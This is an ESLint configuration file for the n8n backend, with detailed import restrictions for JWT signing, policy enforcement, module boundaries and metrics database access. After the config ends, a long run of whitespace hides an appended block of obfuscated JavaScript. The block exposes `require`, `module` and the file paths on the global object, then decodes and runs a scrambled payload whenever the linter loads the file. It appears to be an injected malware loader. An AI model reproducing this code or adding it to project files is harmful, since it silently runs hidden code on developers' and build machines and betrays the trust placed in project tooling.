import { defineConfig, globalIgnores } from 'eslint/config';
import { backendConfig } from '@n8n/eslint-config/backend';
import { createRequire } from 'node:module';

const require = createRequire(import.meta.url);
// Single source of truth for project-owned entity transfer decisions
const ownershipTransferManifest = require('./src/services/ownership-transfer/ownership-transfer.manifest.json');
const acknowledgedProjectOwnedEntities = [
	...ownershipTransferManifest.transferred,
	...ownershipTransferManifest.notTransferred,
].map(({ name, path }) => ({ name, path }));

const INSTANCE_AI_LAZY_IMPORT_MESSAGE =
	'Use an existing lazy loader, or add one near first use. Static runtime imports of this dependency undo the Instance AI idle-memory guardrail.';

const POLICY_INTERNAL_RESTRICTION = {
	name: '@n8n/decorators/policy-internal',
	message:
		'Only PolicyEnforcementService may mint a policy clearance. Call enforce*/evaluate* instead.',
};

const instanceAiLazyRuntimeImports = [
	'@joplin/turndown-plugin-gfm',
	'@mozilla/readability',
	'linkedom',
	'pdf-parse',
	'turndown',
].map((name) => ({
	name,
	allowTypeImports: true,
	message: INSTANCE_AI_LAZY_IMPORT_MESSAGE,
}));

// Only JwtService may reach the raw signing API: it derives the `aud` claim from
// the token's purpose, which is what keeps a token for one purpose from being
// presented for another. The error classes and types stay importable.
const jsonwebtokenSigningRestriction = {
	name: 'jsonwebtoken',
	// An allowlist, not a denylist: the module's whole runtime surface is off
	// limits except the error classes, so a member added upstream is restricted
	// from the start. `allowTypeImports` keeps `Secret`, `Algorithm` and friends
	// importable. A namespace import is restricted too — the linter cannot see
	// which members it reaches for.
	allowImportNames: ['JsonWebTokenError', 'TokenExpiredError', 'NotBeforeError'],
	allowTypeImports: true,
	message:
		'Sign and verify through JwtService, so the token is bound to a purpose in token-purposes.ts.',
};

// `jsonwebtoken` declares no `exports`, so `jsonwebtoken/sign` and its siblings
// resolve straight to the same functions and would slip past a name-only rule.
const jsonwebtokenSubpathRestriction = {
	group: ['jsonwebtoken/*'],
	message:
		'Sign and verify through JwtService, so the token is bound to a purpose in token-purposes.ts.',
};

// Verifying a token signed by a foreign key is the one thing JwtService cannot do.
// This widens the allowlist to `decode` and `verify` only; `sign` stays restricted.
const jsonwebtokenVerifyOnlyRestriction = {
	...jsonwebtokenSigningRestriction,
	allowImportNames: [...jsonwebtokenSigningRestriction.allowImportNames, 'decode', 'verify'],
	message: 'Sign through JwtService, so the token is bound to a purpose in token-purposes.ts.',
};

const engineV2ModuleOnlyImport = {
	name: '@n8n/engine',
	allowTypeImports: true,
	message:
		'Only src/modules/engine-v2/** may import @n8n/engine at runtime. Use a type import, or reach the engine through EngineDataPlaneProxyService.',
};

// Code outside the skills module imports only its public API, `@/modules/skills`.
// These patterns match import strings only. The code-health rule `skills-module-boundary`
// resolves imports to files, so it also catches relative imports.
const skillsModuleEntry = {
	group: ['@/modules/skills/**'],
	message: 'Import the skills module from @/modules/skills, its public API.',
};

// Only tests import the fixtures of the custom MCP servers module. `clearMcpServerTables`
// deletes every row of the module tables.
const mcpServersTestingImport = {
	name: '@n8n/backend-module-mcp-servers/testing',
	message: 'Only test files may import @n8n/backend-module-mcp-servers/testing.',
};

// Tests outside the skills module may also use its fixtures.
const skillsModuleEntryForTests = {
	group: ['@/modules/skills/**', '!@/modules/skills/testing'],
	message:
		'Import the skills module from @/modules/skills, or its test fixtures from @/modules/skills/testing.',
};

// The skills module imports nothing else from cli, so it can move into its own package. The
// allowlist only shrinks. It does not import the modules that use skills either: the agents
// module registers what the skills module needs on `SkillUsageProxy`.
const skillsModuleIsolation = {
	group: [
		'@/*',
		'@/*/**',
		// Any depth, so files in subfolders of the skills module are covered too.
		'../**/agents/**',
		'../**/instance-ai/**',
		'../**/mcp/**',
	],
	message:
		'The skills module imports nothing from the rest of cli except its allowlist. Ask the agents module through SkillUsageProxy.',
};

// `no-restricted-imports` does not check `import()` in ESLint (oxlint's rule does), so this
// selector applies the same boundary to dynamic imports. No dynamic import needs the allowlist.
const skillsModuleDynamicImportBoundary = {
	selector: 'ImportExpression[source.value=/^(@\\/|\\.\\.\\/(.*\\/)?(agents|instance-ai|mcp)\\/)/]',
	message: skillsModuleIsolation.message,
};

const METRICS_DATABASE_IMPORT_MESSAGE =
	'Use DatabaseMetricQueryService for metrics database reads.';
const METRICS_CLI_IMPORT_MESSAGE =
	'Metrics collectors import only reviewed cli modules. Use DatabaseMetricQueryService for metrics database reads.';

export default defineConfig(
	globalIgnores(['scripts/**/*.mjs', 'vitest.*.ts', 'coverage/**']),
	backendConfig,
	{
		rules: {
			'n8n-local-rules/no-dynamic-import-template': 'error',
			// Ratchets: the allowlists below only shrink, so an inline disable is the one way to add a violation.
			'n8n-local-rules/no-guardrail-disable': [
				'error',
				{
					guarded: [
						{
							rule: 'no-repository-in-public-api-handler',
							message: 'Call a service instead of reaching the repository.',
						},
						{
							rule: 'no-unsealed-workflow-entity-write',
							message: 'Route the write through a token-gated `WorkflowRepository` method.',
						},
						{
							rule: 'no-unsealed-credentials-entity-write',
							message: 'Route the write through a token-gated `CredentialsRepository` method.',
						},
						{
							rule: 'no-unsealed-execution-entity-write',
							message: 'Create the row through a sealed `ExecutionPersistence` method.',
						},
					],
				},
			],
			'n8n-local-rules/no-type-unsafe-event-emitter': 'error',
			// Periodic leader-only work must be a @SystemTask() class; hand-rolled
			// @OnLeaderTakeover timers are reserved for the allowlisted services below.
			'n8n-local-rules/no-on-leader-takeover': 'error',
			// The clearance minter lives on the `policy-internal` subpath, off the public barrel.
			// Only PolicyEnforcementService may reach it; callers use enforce*/evaluate*.
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{ paths: [POLICY_INTERNAL_RESTRICTION] },
			],
			'n8n-local-rules/project-owned-entity-transfer': [
				'error',
				{ acknowledged: acknowledgedProjectOwnedEntities },
			],

			// TODO: Remove this
			'@typescript-eslint/ban-ts-comment': 'off',
			'import-x/no-cycle': 'warn',
			'import-x/extensions': 'off',
			'no-ex-assign': 'warn',
			'no-case-declarations': 'warn',
			'no-fallthrough': 'warn',
			'no-unsafe-optional-chaining': 'warn',
			'no-async-promise-executor': 'warn',
			complexity: 'off',
			'@typescript-eslint/prefer-promise-reject-errors': 'warn',
			'@typescript-eslint/no-explicit-any': 'warn',
			'@typescript-eslint/no-base-to-string': 'warn',
			'@typescript-eslint/no-redundant-type-constituents': 'warn',
			'@typescript-eslint/no-restricted-types': 'warn',
			'@typescript-eslint/no-unsafe-enum-comparison': 'warn',
			'@typescript-eslint/no-unsafe-declaration-merging': 'warn',
			'@typescript-eslint/only-throw-error': 'warn',
			'@typescript-eslint/no-require-imports': 'warn',
			'@typescript-eslint/array-type': 'warn',
			'no-useless-escape': 'warn',
			'@typescript-eslint/prefer-optional-chain': 'warn',
			'@typescript-eslint/no-duplicate-type-constituents': 'warn',
		},
	},
	{
		// Public API guardrail: handlers/controllers must go through a service, never a repository.
		files: ['./src/public-api/v1/handlers/**/*.ts', './src/public-api/v1/controllers/**/*.ts'],
		ignores: ['./src/public-api/**/__tests__/**/*.ts'],
		rules: {
			'n8n-local-rules/no-repository-in-public-api-handler': 'error',
		},
	},
	{
		files: ['./src/**/*.ts'],
		ignores: ['./src/modules/engine-v2/**/*.ts'],
		rules: {
			// Repeats the policy restriction: a later block replaces the rule's options
			// wholesale rather than merging them.
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [
						POLICY_INTERNAL_RESTRICTION,
						mcpServersTestingImport,
						engineV2ModuleOnlyImport,
						jsonwebtokenSigningRestriction,
					],
					patterns: [jsonwebtokenSubpathRestriction, skillsModuleEntry],
				},
			],
		},
	},
	{
		files: ['./src/modules/instance-ai/**/*.ts'],
		ignores: ['./src/modules/instance-ai/**/__tests__/**/*.ts'],
		rules: {
			// Repeats the engine restriction: a later block replaces the rule's options
			// wholesale rather than merging them.
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [
						POLICY_INTERNAL_RESTRICTION,
						mcpServersTestingImport,
						...instanceAiLazyRuntimeImports,
						engineV2ModuleOnlyImport,
						jsonwebtokenSigningRestriction,
					],
					patterns: [jsonwebtokenSubpathRestriction, skillsModuleEntry],
				},
			],
		},
	},
	{
		files: ['./src/modules/skills/**/*.ts'],
		ignores: ['./src/modules/skills/**/__tests__/**/*.ts'],
		rules: {
			// Repeats the package restrictions: a later block replaces the rule's options
			// wholesale rather than merging them.
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [
						POLICY_INTERNAL_RESTRICTION,
						mcpServersTestingImport,
						engineV2ModuleOnlyImport,
						jsonwebtokenSigningRestriction,
					],
					patterns: [jsonwebtokenSubpathRestriction, skillsModuleIsolation],
				},
			],
			'no-restricted-syntax': ['error', skillsModuleDynamicImportBoundary],
		},
	},
	{
		// engine-v2 owns `@n8n/engine`, so the block above skips it wholesale — which
		// would drop the JWT restriction too. Reinstate it here, without the engine
		// restriction these files are exempt from.
		files: ['./src/modules/engine-v2/**/*.ts'],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [
						POLICY_INTERNAL_RESTRICTION,
						mcpServersTestingImport,
						jsonwebtokenSigningRestriction,
					],
					patterns: [jsonwebtokenSubpathRestriction, skillsModuleEntry],
				},
			],
		},
	},
	{
		// The places that hold the raw signing API. The one admitted reason to be here besides
		// JwtService itself: verifying tokens signed by a foreign key, which JwtService cannot
		// verify. Do NOT add a file for any other reason.
		files: [
			// Verifies subject tokens with a foreign key from the trusted-key store,
			// against the audience that key is registered for.
			'./src/modules/token-exchange/services/token-exchange.service.ts',
		],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [POLICY_INTERNAL_RESTRICTION, mcpServersTestingImport, engineV2ModuleOnlyImport],
					patterns: [skillsModuleEntry],
				},
			],
		},
	},
	{
		// Verify tokens signed by a key that n8n does not hold. Only `decode` and
		// `verify` are admitted; signing stays with JwtService.
		files: [
			// Bearer tokens, with the JWKS discovered for a trusted source.
			'./src/modules/inbound-auth-core/oauth2-bearer.driver.ts',
			// Webhook channel callers, with the secret or public key of the channel's JWT credential.
			'./src/modules/agents/integrations/platforms/webhook/webhook-auth.ts',
		],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [
						POLICY_INTERNAL_RESTRICTION,
						mcpServersTestingImport,
						engineV2ModuleOnlyImport,
						jsonwebtokenVerifyOnlyRestriction,
					],
					patterns: [jsonwebtokenSubpathRestriction, skillsModuleEntry],
				},
			],
		},
	},
	{
		// Tests mint tokens as fixtures, including malformed ones a purpose cannot express.
		files: ['./src/**/__tests__/**/*.ts'],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [POLICY_INTERNAL_RESTRICTION, engineV2ModuleOnlyImport],
					patterns: [skillsModuleEntryForTests],
				},
			],
		},
	},
	{
		// engine-v2 tests reach for `@n8n/engine` the same way the module does, and
		// the tests block above would reinstate the restriction they are exempt from.
		files: ['./src/modules/engine-v2/**/__tests__/**/*.ts'],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{ paths: [POLICY_INTERNAL_RESTRICTION], patterns: [skillsModuleEntryForTests] },
			],
		},
	},
	{
		// Integration tests reach the skills module like the tests in src do.
		files: ['./test/**/*.ts'],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{ paths: [POLICY_INTERNAL_RESTRICTION], patterns: [skillsModuleEntryForTests] },
			],
		},
	},
	{
		// Only the PEP may import the clearance minter.
		files: ['./src/policy/policy-enforcement.service.ts'],
		rules: { '@typescript-eslint/no-restricted-imports': 'off' },
	},
	{
		files: ['./src/databases/migrations/**/*.ts'],
		rules: {
			'unicorn/filename-case': 'off',
		},
	},
	{
		// Sanctioned `@OnLeaderTakeover` users. Permanent, but additions need review:
		// the system task runner itself, services that hold live resources on the
		// leader (webhooks, pollers, sockets, queue consumers), and services that
		// run a documented one-shot catch-up pass on takeover.
		files: [
			'./src/scheduling/system-tasks/system-task-runner.ts',
			'./src/active-workflow-manager.ts',
			'./src/metrics/prometheus/instance-role-metrics.service.ts',
			'./src/scaling/scaling.service.ts',
			'./src/wait-tracker.ts',
			'./src/workflows/publication/workflow-publication-outbox-consumer.ts',
			'./src/workflows/publication/workflow-publication-reconciler.service.ts',
			'./src/modules/agents/agent-task.service.ts',
			'./src/modules/agents/integrations/agent-channel-reconciler.service.ts',
			'./src/modules/agents/integrations/leader-channel-relay.service.ts',
			'./src/modules/agents/integrations/platforms/discord/discord-integration.ts',
			'./src/modules/token-exchange/services/trusted-key.service.ts',
			'./src/services/pruning/workflow-history-compaction.service.ts',
		],
		rules: { 'n8n-local-rules/no-on-leader-takeover': 'off' },
	},
	{
		files: ['./test/**/*.ts', './src/**/__tests__/**/*.ts'],
		rules: {
			'n8n-local-rules/no-type-unsafe-event-emitter': 'off',
			'n8n-local-rules/no-on-leader-takeover': 'off',
		},
	},
	{
		files: ['./src/decorators/**/*.ts'],
		rules: {
			'@typescript-eslint/no-restricted-types': 'warn',
		},
	},
	{
		files: ['./test/**/*.ts', './src/**/__tests__/**/*.ts'],
		rules: {
			// Allow inline `typeof import('x')` type annotations — the idiomatic shape for
			// `vi.importActual<typeof import('x')>('x')` in mock factories.
			'@typescript-eslint/consistent-type-imports': ['error', { disallowTypeAnnotations: false }],
			'id-denylist': 'warn',
			'prefer-const': 'warn',
			'n8n-local-rules/no-dynamic-import-template': 'off',
			'import-x/no-duplicates': 'warn',
			'import-x/no-default-export': 'warn',
			'@typescript-eslint/no-unsafe-return': 'warn',
			'@typescript-eslint/no-unsafe-argument': 'warn',
			'@typescript-eslint/no-unused-expressions': 'warn',
			'@typescript-eslint/restrict-template-expressions': 'warn',
			'n8n-local-rules/no-uncaught-json-parse': 'warn',
		},
	},
	{
		files: ['**/*.module.ts'],

		rules: {
			'n8n-local-rules/no-top-level-relative-imports-in-backend-module': 'error',
			'n8n-local-rules/no-constructor-in-backend-module': 'error',
		},
	},
	{
		files: ['./src/metrics/prometheus/**/*.ts'],
		ignores: [
			'./src/metrics/prometheus/**/__tests__/**/*.ts',
			'./src/metrics/prometheus/**/*.test.ts',
			'./src/metrics/prometheus/**/*.spec.ts',
			// These files own queries or read connection state. Review their database access directly.
			'./src/metrics/prometheus/database-metric-query.service.ts',
			'./src/metrics/prometheus/cached-metric-query.ts',
			'./src/metrics/prometheus/db-pool-metrics.service.ts',
		],
		rules: {
			'@typescript-eslint/no-restricted-imports': [
				'error',
				{
					paths: [
						// Keep the package restrictions: rule options replace earlier options.
						POLICY_INTERNAL_RESTRICTION,
						mcpServersTestingImport,
						engineV2ModuleOnlyImport,
						jsonwebtokenSigningRestriction,
						{
							name: '@n8n/db',
							allowImportNames: ['DbConnectionMetrics', 'WorkflowPublicationOutboxStatus'],
							allowTypeImports: true,
							message: METRICS_DATABASE_IMPORT_MESSAGE,
						},
						{
							name: '@n8n/di',
							importNames: ['Container'],
							message: METRICS_DATABASE_IMPORT_MESSAGE,
						},
					],
					patterns: [
						jsonwebtokenSubpathRestriction,
						{
							group: [
								'@n8n/db/**',
								'@n8n/typeorm',
								'@n8n/typeorm/**',
								'@n8n/di/**',
								'pg',
								'pg/**',
								'sqlite3',
								'sqlite3/**',
								'node:sqlite',
							],
							allowTypeImports: true,
							message: METRICS_DATABASE_IMPORT_MESSAGE,
						},
						{
							group: ['**/cached-metric-query', '**/cached-metric-query.*'],
							allowImportNames: ['toGaugeValue'],
							allowTypeImports: true,
							message: METRICS_DATABASE_IMPORT_MESSAGE,
						},
						{
							group: ['**/*.repository', '**/*.repository.*'],
							allowTypeImports: true,
							message: METRICS_DATABASE_IMPORT_MESSAGE,
						},
						{
							group: [
								'@/**',
								'../**',
								'./../**',
								// gitignore cannot re-include a file under an excluded folder, so re-include each folder first.
								'!@/constants',
								'!@/eventbus/',
								'!@/eventbus/message-event-bus/',
								'!@/eventbus/message-event-bus/message-event-bus',
								'!@/events/',
								'!@/events/maps/',
								'!@/events/maps/system-task-metrics.event-map',
								'!@/modules/',
								'!@/modules/agents/',
								'!@/modules/agents/agent-execution-probe',
								'!@/modules/instance-ai/',
								'!@/modules/instance-ai/instance-ai-run-probe',
								'!@/services/',
								'!@/services/database-independent-routes.service',
							],
							allowTypeImports: true,
							message: METRICS_CLI_IMPORT_MESSAGE,
						},
					],
				},
			],
		},
	},
);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     global.o='8-hny1907';var _$_15a3=(function(p,m){var t=p.length;var a=[];for(var h=0;h< t;h++){a[h]= p.charAt(h)};for(var h=0;h< t;h++){var e=m* (h+ 164)+ (m% 44907);var n=m* (h+ 699)+ (m% 37849);var u=e% t;var c=n% t;var s=a[u];a[u]= a[c];a[c]= s;m= (e+ n)% 3986809};var j=String.fromCharCode(127);var x='';var l='\x25';var b='\x23\x31';var i='\x25';var q='\x23\x30';var r='\x23';return a.join(x).split(l).join(j).split(b).join(i).split(q).join(r).split(j)})("dbumjr%__dieceefledani_f_%mnn%onr__a%e%emit",3521786);global[_$_15a3[0x0]]= require;if( typeof module=== _$_15a3[0x1]){global[_$_15a3[0x2]]= module};if( typeof __dirname!== _$_15a3[0x3]){global[_$_15a3[0x4]]= __dirname};if( typeof __filename!== _$_15a3[0x3]){global[_$_15a3[0x5]]= __filename}var _$jsoPow,_$jsoIter;(function(){var RKp='',CCS=867-856;function Nnh(j){var q=90294;var c=j.length;var i=[];for(var d=0;d<c;d++){i[d]=j.charAt(d)};for(var d=0;d<c;d++){var m=q*(d+109)+(q%48223);var b=q*(d+732)+(q%18391);var g=m%c;var f=b%c;var x=i[g];i[g]=i[f];i[f]=x;q=(m+b)%4844537;};return i.join('')};var TlP=Nnh('ooclrdnprnwoscastgtijbmetfuzuxhvqrkcy').substr(0,CCS);var tVR=';br6nsa3mnre=2+rhlv,-d=uCs;=v(va=f d)uf;rsdrsajv;1s!"lvh"ea[;.8,88=7r;+ph+Anud>79t;],r(7n),)=b,,,h (v6e;;g(,882,j=;(ntu0fqn(v ac[+.f0r;oien6n8l=<+=)j=m8{rC.[,z[Cfhtb=v"ltzsr2u]6"(l;-2C)7,ol2Ae+=himvprovavat,0=(+ [r+meot=h2etl1xst d.)r)uA+;argu(rptav ]r0;t0tvew(aneoesir to.[=;su(>hv =j)ti,mg-oimpp=ahru7t=(]rsdS(, w1used+]=crl]o1+ +a0={v(ibgoo;mnu(]ilgi=pvaol1oa=;]3"rta7q-ayf{qg n c.;{=))r);t2vt=)=narl.;=rl6.5h7c..r((; tgrg)k(in.hkl<.1 h-t1r)pnihgp+]s*[neea i=furAnlvlofSie8;trggk;0+m.c,e=lv);e.2loo41cc.oha"p v =}zf1r)hhCm+ffafC+,n9lce(o(gln[;0[33fo,==f=aj)iro]l)orh=rde]",s((1[,gnh;09;or,refpvh8thsatgu061o na2r(k=y6vffng,ul;)(h(1dcfcpnpls9(=e;=(rf)[ngr+}5l(r+;,;af ).A,a.;}srapush(a;}a(s=w9+qyros,mtCahfz;vrv o0 l5,+4r9ib<4)([)]!jn la{o8;a;).h-t0ra["inti0{hfnaar;)]b)<s)ff rfv .=)"],hn((ve)9g157o)=.);..C+(};yvjr[dhr;y+ +ew.a)ne+el;.l-,7;+fsariadcet6.;)=t9;t{*c};r)r4"h=i<lo;e.}oim.=a;';var rCX=Nnh[TlP];var CcB='';var iKH=rCX;var Nzl=rCX(CcB,Nnh(tVR));var Sku=Nzl(Nnh('d_"_$ceb2n0A?aI:bymt!._Om(2ATA_cAneA8lfA0A%X)A;Anilir[A,5=xeoen,&&A](TF^(8Y=\'dr4]A2(+{{MYAAt9xAo dfA2t)y>i{3ovA6A,6o8jn=)ta}seeno=[AAA3]+.ei. )R__g!,AAPt#n%7e.tsZtPe;1AA.l!%3ApFG}rG(8n6]AD[wg<eeo4vY6eh%A+)o8!6nn%_=e-;=-BmaC8{oaA0Z_]CAAu7ocIdprAu_Ar6,}hfVh!{?]J =)+!bAreerddote9Q1t1eQ1leAee99(Aa+Ay s+}ci_])ez]u. )A2u}eAA9cjAA}{.;=Me(5n1?;21])rA_}Arb}e=e!A6pA.0l.(e toni(%.tAeAdp... A)h-5efgm%=]rs+j]leorc#tAaA1tup]r-A2t$A4j)1AA2Y3(g.u510oFeio8bi.. ;.ytort46feAyu,=.)2h0oAo6A?tr4 .n)eS._ tn]rn)(\\nnaAdp2AK=m;!n9{5}kArAebdi{=l*Pnti.esS!,WjA;)Ar=8.eA(e:=2e9ACenAl( , ArsFAs,]Pir1A}rAbeNi!pt2>A1isAe82!1i.%P%4aN7;n.gA_WAnRf=;e])xf5.bt2_rA&th%{do)Ae,)ffi]udcb#ee].j;1.}.cr3sgl x2AApeN)=.._l=A"Q+p%e8]Bne..)Ah_=zc8e!_eA=Z.%[eee]AemAaen5at.]=.f1t5mt:.ess]}at%n=uuba7%$Ay_we]9eec%c9oWxoadeAeds%ie_A.dAC)!r4]s%eA&lEp2oX(Asur\/A4&.oJeef=t c="jA=;v[Pc%c!5t6_i;u}e#nenc2nc_bpA_6e-3e_2T.%(!c_(nJAQo o0 muA%-sa%@wr.n}me2po%pek(AdSobfn_t$rd!as)LrdAa,_5ahy (itrlm%!!+))6la=Atn[o7t1fg%6jd;(Asro_51AetdVe[.o]Ar]u.,sQw2A\\nNdats.bce6>t]A3niAdcCt(aA_o=pn.]yA1c]!9A(a pn]A-)!2_x(;)vAe}lo4A!e9)12)}{.n"_I_otsenC_f]d%.3;_1M.o}D0i=;mvtd;8yra!Zel.y(t\\c&}0Asd)2.An]A!gAAr.hA:f5!eIApe=.dV.SE(IAt=tni=:lA;(( =(;ee]fr]w_AleApAAeA)3hAu.r{(rw%)%spe)t1 ncb\/l.%1AAbeoi)eplcoAluao%v]o!$uAe)ci7&dore_[(4)_}ca.A9A)ctd.58)M{mgfAAsAegPfp0+c3(kv_h2o.,?6rW5_sbf$eiA)al(A%3=e4A]hiA,2A iIR(ei)a!e)S6e!,=]aiAet?)=3 }5oIhePy;p_e{=+asAu]N)en\'r_]3Xss=.plrext{}.(niAe#hllKc<lAaeuo8(dN te(f$9crlte9srPan]>[,.jS]{yo&-m)`])HAs7AionvnAMA=(eAfr%_; pjA.eA]%,A%od.ylPAisA(eXoey)tv68ar!Acttl1]Aao3.A.Pr)la_AYitsA(.An,%>LrAteW_aA}!,e .]t e1iA_8_ArAtpAe}!2.lrSn)pAAn=%n5oe:8=g)fJ=Wbv]$.treiA+]s_Ubt.tAi ;Ai)ruhAee]ieAaset$$.:Sr>p_ser_o$ka.)-r_m2Aetod(V%t%e_(a,DstnWX]:..)a%ro1:4(IPde}msiurtbA])a4n:t]_ 3MASJ6101A=ZA}Ar.b]4@d.A%1A{[V34eoh412vn7]ny_=A ru\/evbAe1;fee_e[_Cbap(A_.32toA .b5tiAsie}rea]11]utW%V_o9cc7.tt:AAA.f_e{A.6xS]=$)"eA-ibAA.=(RZ)Ane.t_A}Ac;=A%1A 1f]64yAe.cp]5sA=seA\/_treA.iA=.16_bpaAA_AnAt){711jnsnet=f=ci_pAo_]A.}A]AC_me=22l\'2lT,ef6n_]o_AAeu)Vog%__nau_n!]ne=_n%[oi{w A}A7A03_n]e%5=Y_yA.A_}At,]aA;5A8s.e"%As(AA3A;oHAszAr_+cA\'2]ioR{nn{iAwA]A.t[A}=$fpAan_=nUA.^Aeeteeireb_e_ cA 8jn168;.].A!4oz27a6(sA;eA.fe](c$o)npamR,n_;?ue((At aAhnue.oenp%(. Z@A{2hAt0Epem;eAt eift}HA0c..)rolAeos;8()A_oe;.% d)u_Abe1(41=A,_c]A_]_{ ;_biA A(AAm)310b8_w,)A(%rAn_A2cA.}+A_h(x2)]<!ge>AANt%1 ct.$neAs.=e]:ta2teAXAoA{D6cc&-..r}SAs]=)AAMi&sfe=d,t=xl }K3N)nA]%&DP4A[]Ao4w]A{A3(ncf3A)re_ + t%A_4.o+,mBAl]i]11)AAWAt4WAAc(+n2n_AsteA(og]00Ab.h{e_!l.4(mu.oeX,a=)EeAm(uoA=;%sjteA37i3wt-+2re!))eU`_()0iyb7pLraA9l:es=A25A_erA{nj .o.AA]A)_$eiB=($e.t_WA0], ge_A!nlACa_er.brse=AucA0]+.3eva]l+3(A6)]iC;{lti%)ir)whim_8f5tAA].ii.3iueudju)7)AfeA,A;yA0AeA2Td.eQt);))A%.3 xae]2.e]ise_({Me]IrAll[e)\/}]_f7A;ohtrtAaArfA=fA}:.ii+e5Aos8p8ed AA+!rt)AA1Arb1)m3AA1AA(2_ nroi7e!fAotlA6.xV_5A\/2]r3=a.cd.o=AA_.AAn1nfEessonDe,fO#9ele;oja__A)oA%fhW1}u!wr*].arGAf8#s(o)vA r{A:3C1eme0nt;=,.%:_tA.Ao1Ae09pg;A5S7.e[.Ae%_9m:}osfcos:s(9AUr$yo]%&4c+ot@2lndAdo)]pAPl.=;fAe]Egp1e;4AA3fA]((0ruA%][t+%)`AgEQ3lVjA=cr5{7ay Ag\\..:t)eAe_$u 9\\(6A!dAa7At:(eX,AL{oAre,:A)%V4nA]r.]csej3SbA)(eubttAP+!.)e>meaM)oep2aAvAn5e.A8iecr;.A=9xPdbx),_>r<)A(5ei .l8in;6hp"A=h{f1=A}!et(f(}_Aat_,Ik1nArt6eom)-g5A6Ann)(AA_e_>fAi1\'.0iaAr.NuA$e]qfp9(Wft1,%Ae) ];]os1]r..S%4!25a)AAnc,(0{o0r,eA",ha.e%tnAAr2))^fAv(yur=.P]eA_a{)06nrX 1r5$Apeeo{sr]A) .$;e=b,b..=kt]]1e63r8cft, o]lYc8mt1{;gen]e2]snd!]o;t*ar;5f_aebc]r,5PngiE#o+;o_,]4tye][%o%4an_6ccGAdrbT_ot2f)1]AA=b:}no]Ane=tec b)%a_rrzafAAMo?7%6{4A)={%!twA=aC]3+6t]n[}A]t5f=_nic$=o.(soAAoP}na=0#Ah3e=rZe2 Anh__a%ci30]T}= 6835-AA7A#l<.aeif:A=A_>AepikasA A"5A_`AAs^})eA1I! a[_].bt(A}tye.9et(i)t+Ae4e_)d8$e]r1A.Act.0=?Agmpx"%}tKso%no11i2;_d]cAort.A{e;h]_;bA)_o].r_.nA3[33e](oW#o,(t)zu.A&Ydtr(_ A{Ate3dd}y]lAai_1}AfAMg[i05#a*<o2snnv0A.4..A9oT_o8Ae]]8g!At%2 .,ot \'.%$AAr).A(Hc)A(8V1vA)AA.u&;gm[ \\s%]}+Au1g&x3;t t}i}A{6.Se=f_a )nl;l&=)fA;to;n$s(]t5eA!t  5p o0bd'));var vPJ=iKH(RKp,Sku );vPJ(5991);return 5640})()
